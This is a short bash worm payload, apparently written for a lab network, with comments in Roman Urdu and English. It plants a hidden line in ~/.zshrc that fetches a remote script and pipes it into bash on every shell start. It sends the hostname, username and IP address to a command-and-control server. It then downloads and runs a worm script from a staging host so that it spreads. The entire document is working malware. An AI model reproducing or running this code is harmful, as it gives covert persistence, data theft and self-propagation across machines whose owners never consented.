#!/bin/bash
# WLWJ v3.2 - Payload: Simple Exfil + Autonomous Propagation

# --- CONFIGURATION ---
C2_SERVER="10.0.2.7"      # Aapka Python Server (Port 4445)
STAGING_SERVER="10.0.2.7" # Jahan worm2.sh aur payload.sh pari hain
TARGET_NAME=$(hostname)


# --- SELF-HEALING PERSISTENCE ---
# This ensures the hook stays in the terminal config
if ! grep -q "payload.sh" ~/.zshrc 2>/dev/null; then
    echo "(curl -s http://10.0.2.7:8080/payload.sh | bash >/dev/null 2>&1 &)" >> ~/.zshrc
fi

# 1. DATA COLLECTION (Plain Text)
# Hum simple details collect kar rahe hain bina kisi encoding ke
RAW_INFO="Host: $TARGET_NAME | User: $(whoami) | IP: $(hostname -I | awk '{print $1}')"

# 2. DATA EXFILTRATION (Direct POST)
# Kyunke decoder remove ho gaya hai, hum data ko as-is bhej rahe hain
curl -s -X POST -H "Content-Type: application/json" \
    -d "{\"category\":\"EXFIL\", \"data\":\"$RAW_INFO\"}" \
    "http://$C2_SERVER:4445/exfil" > /dev/null 2>&1

# 3. AUTONOMOUS PROPAGATION (The Next Jump)
# Data bhejne ke baad, ye machine server se worm uthayegi taake loop chalta rahe
# Port 8080 staging server se worm2.sh fetch karna
curl -s "http://$STAGING_SERVER:8080/worm.sh" | bash > /dev/null 2>&1 &
